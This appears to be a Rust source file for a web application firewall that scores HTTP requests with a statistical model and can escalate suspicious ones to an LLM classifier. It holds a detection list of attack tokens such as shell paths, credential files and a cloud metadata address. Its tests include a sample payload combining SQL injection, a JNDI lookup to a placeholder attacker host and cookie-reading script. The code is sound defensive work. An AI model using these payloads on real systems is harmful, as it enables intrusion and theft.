use std::env;
use std::time::Duration;

use async_trait::async_trait;
use neurawaf_core::config::{AiConfig, AiProvider};
use neurawaf_core::models::{AiAssessment, InspectionRequest, ThreatCategory};
use neurawaf_rules::decode_multi_pass;
use serde::{Deserialize, Serialize};
use tracing::warn;

#[async_trait]
pub trait AiAnalyzer: Send + Sync {
    fn name(&self) -> &'static str;
    async fn analyze(&self, req: &InspectionRequest) -> AiAssessment;
}

pub fn build_analyzer(config: &AiConfig) -> Box<dyn AiAnalyzer> {
    match config.provider {
        AiProvider::LocalStatistical => Box::new(LocalStatisticalAnalyzer::new()),
        AiProvider::OpenAiCompatible => Box::new(OpenAiCompatibleAnalyzer::new(config.clone())),
    }
}

/// Offline, zero-latency statistical & lexical anomaly scorer.
///
/// Extracts structural features (Shannon entropy, metacharacter density, encoding density,
/// suspicious lexical token hits, and nesting/length anomalies) and combines them through a
/// calibrated logistic model producing a threat probability in `[0.0, 1.0]`.
#[derive(Debug, Default, Clone)]
pub struct LocalStatisticalAnalyzer;

impl LocalStatisticalAnalyzer {
    pub fn new() -> Self {
        Self
    }

    pub fn score_request(&self, req: &InspectionRequest) -> AiAssessment {
        let raw_payload = req.inspectable_payload();
        let decoded = decode_multi_pass(&raw_payload.replace('+', " "), 2);
        let lower = decoded.to_ascii_lowercase();

        let mut signals = Vec::new();
        let mut logit: f32 = -3.4; // Low prior probability for benign traffic (~0.032)

        const TOKENS: &[&str] = &[
            "union select",
            "information_schema",
            "sleep(",
            "benchmark(",
            "waitfor delay",
            "<script",
            "javascript:",
            "onerror=",
            "onload=",
            "document.cookie",
            "eval(",
            "fromcharcode",
            "../",
            "/etc/passwd",
            "cmd.exe",
            "/bin/sh",
            "/bin/bash",
            "powershell",
            "169.254.169.254",
            "xp_cmdshell",
            "concat(",
            "char(",
            "base64_decode",
            "<?php",
            "${jndi:",
        ];

        let token_hits: usize = TOKENS.iter().filter(|t| lower.contains(**t)).count();
        if token_hits > 0 {
            logit += (token_hits as f32 * 2.15).min(6.5);
            signals.push(format!("suspicious_lexical_tokens={token_hits}"));
        }

        let meta_chars = decoded
            .chars()
            .filter(|c| matches!(c, '\'' | ';' | '|' | '<' | '>' | '`' | '$' | '\\'))
            .count();
        let len = decoded.chars().count().max(1);
        let meta_ratio = meta_chars as f32 / len as f32;
        if meta_chars >= 3 && meta_ratio > 0.04 {
            logit += (meta_ratio * 18.0).min(3.2);
            signals.push(format!("metachar_density={meta_ratio:.3}"));
        }

        let percent_count = raw_payload.matches('%').count();
        let hex_escape_count =
            raw_payload.matches("\\x").count() + raw_payload.matches("\\u").count();
        let enc_total = percent_count + hex_escape_count;
        let enc_ratio = enc_total as f32 / raw_payload.len().max(1) as f32;
        if enc_total >= 6 && enc_ratio > 0.12 {
            logit += (enc_ratio * 12.0).min(3.0);
            signals.push(format!("obfuscation_encoding_ratio={enc_ratio:.3}"));
        }

        let inspect_body_or_query = req.query.as_deref().unwrap_or("").to_string() + &req.body;
        if inspect_body_or_query.len() >= 48 {
            let entropy = shannon_entropy(&inspect_body_or_query);
            if entropy > 4.75 {
                logit += ((entropy - 4.75) * 2.6).min(2.8);
                signals.push(format!("high_shannon_entropy={entropy:.2}"));
            }
        }

        let path_depth = req.path.split('/').filter(|s| !s.is_empty()).count();
        if path_depth > 10 {
            logit += 1.1;
            signals.push(format!("excessive_path_depth={path_depth}"));
        }
        if req.query.as_deref().map_or(0, str::len) > 1024 {
            logit += 1.3;
            signals.push("oversized_query_string".to_string());
        }

        if lower.contains("-- ") || lower.contains("/*") || decoded.contains('\0') {
            logit += 1.9;
            signals.push("comment_or_null_marker".to_string());
        }

        let score = sigmoid(logit).clamp(0.0, 1.0);
        let (category, reasoning) = if score >= 0.65 {
            (
                Some(ThreatCategory::StatisticalAnomaly),
                format!(
                    "Local AI anomaly scorer flagged high-risk payload signals: {}",
                    signals.join(", ")
                ),
            )
        } else if !signals.is_empty() {
            (
                None,
                format!(
                    "Elevated signals observed below threshold: {}",
                    signals.join(", ")
                ),
            )
        } else {
            (None, "Traffic features match normal baseline.".to_string())
        };

        AiAssessment {
            analyzer: "local_statistical".to_string(),
            score,
            category,
            reasoning,
            signals,
        }
    }
}

#[async_trait]
impl AiAnalyzer for LocalStatisticalAnalyzer {
    fn name(&self) -> &'static str {
        "local_statistical"
    }

    async fn analyze(&self, req: &InspectionRequest) -> AiAssessment {
        self.score_request(req)
    }
}

/// Hybrid LLM analyzer that runs `LocalStatisticalAnalyzer` first and escalates borderline or
/// suspicious requests to any OpenAI-compatible Chat Completions endpoint (OpenAI, Ollama, vLLM).
pub struct OpenAiCompatibleAnalyzer {
    config: AiConfig,
    local: LocalStatisticalAnalyzer,
    client: reqwest::Client,
}

impl OpenAiCompatibleAnalyzer {
    pub fn new(config: AiConfig) -> Self {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_millis(config.timeout_ms.max(250)))
            .build()
            .expect("failed to build AI HTTP client");
        Self {
            config,
            local: LocalStatisticalAnalyzer::new(),
            client,
        }
    }

    async fn query_llm(&self, req: &InspectionRequest) -> anyhow::Result<LlmVerdictPayload> {
        let endpoint = self
            .config
            .endpoint
            .as_deref()
            .ok_or_else(|| anyhow::anyhow!("missing ai.endpoint"))?;
        let model = self.config.model.as_deref().unwrap_or("gpt-4o-mini");

        let prompt = format!(
            "Analyze this HTTP request for web security attacks (SQLi, XSS, SSRF, RCE, path traversal, zero-day obfuscation).\n\
             Respond strictly with compact JSON: {{\"score\": <0.0-1.0>, \"reasoning\": \"<brief>\"}}.\n\
             Method: {}\nPath: {}\nQuery: {}\nBody (truncated): {}",
            req.method,
            req.path,
            req.query.as_deref().unwrap_or(""),
            req.body.chars().take(1024).collect::<String>(),
        );

        let body = ChatCompletionRequest {
            model: model.to_string(),
            temperature: 0.0,
            messages: vec![
                ChatMessage {
                    role: "system".to_string(),
                    content: "You are a strict Web Application Firewall security classifier. Output valid JSON only.".to_string(),
                },
                ChatMessage {
                    role: "user".to_string(),
                    content: prompt,
                },
            ],
        };

        let mut http_req = self.client.post(endpoint).json(&body);
        if let Ok(api_key) = env::var(&self.config.api_key_env) {
            if !api_key.trim().is_empty() {
                http_req = http_req.bearer_auth(api_key);
            }
        }

        let resp = http_req.send().await?.error_for_status()?;
        let parsed: ChatCompletionResponse = resp.json().await?;
        let content = parsed
            .choices
            .first()
            .map(|c| c.message.content.trim())
            .ok_or_else(|| anyhow::anyhow!("LLM response contained no choices"))?;

        let trimmed = content
            .trim_start_matches("```json")
            .trim_start_matches("```")
            .trim_end_matches("```")
            .trim();
        let verdict: LlmVerdictPayload = serde_json::from_str(trimmed)?;
        Ok(verdict)
    }
}

#[async_trait]
impl AiAnalyzer for OpenAiCompatibleAnalyzer {
    fn name(&self) -> &'static str {
        "openai_compatible"
    }

    async fn analyze(&self, req: &InspectionRequest) -> AiAssessment {
        let local_assessment = self.local.score_request(req);

        if local_assessment.score < self.config.escalation_threshold {
            return local_assessment;
        }

        match self.query_llm(req).await {
            Ok(llm) => {
                let score = llm.score.clamp(0.0, 1.0);
                let mut signals = local_assessment.signals;
                signals.push("llm_semantic_escalated".to_string());
                AiAssessment {
                    analyzer: "openai_compatible".to_string(),
                    score,
                    category: (score >= 0.65).then_some(ThreatCategory::AiSemantic),
                    reasoning: llm.reasoning,
                    signals,
                }
            }
            Err(err) => {
                warn!(
                    request_id = %req.request_id,
                    error = %err,
                    "External AI analyzer failed; falling back to local statistical scorer"
                );
                local_assessment
            }
        }
    }
}

#[derive(Serialize)]
struct ChatCompletionRequest {
    model: String,
    temperature: f32,
    messages: Vec<ChatMessage>,
}

#[derive(Serialize, Deserialize)]
struct ChatMessage {
    role: String,
    content: String,
}

#[derive(Deserialize)]
struct ChatCompletionResponse {
    choices: Vec<ChatChoice>,
}

#[derive(Deserialize)]
struct ChatChoice {
    message: ChatMessage,
}

#[derive(Deserialize)]
struct LlmVerdictPayload {
    score: f32,
    reasoning: String,
}

fn sigmoid(x: f32) -> f32 {
    1.0 / (1.0 + (-x).exp())
}

fn shannon_entropy(s: &str) -> f32 {
    let mut counts = [0u32; 256];
    let bytes = s.as_bytes();
    if bytes.is_empty() {
        return 0.0;
    }
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f32;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f32 / len;
            -p * p.log2()
        })
        .sum()
}

#[cfg(test)]
mod tests {
    use std::collections::HashMap;
    use std::net::{IpAddr, Ipv4Addr};

    use super::*;

    #[test]
    fn benign_json_payload_scores_low() {
        let analyzer = LocalStatisticalAnalyzer::new();
        let req = InspectionRequest::new(
            IpAddr::V4(Ipv4Addr::LOCALHOST),
            "POST",
            "/api/v1/orders",
            Some("currency=USD".to_string()),
            HashMap::new(),
            r#"{"item":"keyboard","quantity":2,"notes":"deliver to front desk"}"#,
        );
        let assessment = analyzer.score_request(&req);
        assert!(
            assessment.score < 0.25,
            "expected low score for benign JSON, got {}",
            assessment.score
        );
    }

    #[test]
    fn obfuscated_attack_payload_scores_high() {
        let analyzer = LocalStatisticalAnalyzer::new();
        let req = InspectionRequest::new(
            IpAddr::V4(Ipv4Addr::LOCALHOST),
            "POST",
            "/search",
            Some(
                "q=%27%20UNION%20SELECT%20char(65)%20FROM%20information_schema.tables%20--%20"
                    .to_string(),
            ),
            HashMap::new(),
            "${jndi:ldap://evil.example/a}; <script>eval(document.cookie)</script>",
        );
        let assessment = analyzer.score_request(&req);
        assert!(
            assessment.score >= 0.80,
            "expected high score for multi-vector attack, got {}",
            assessment.score
        );
    }
}
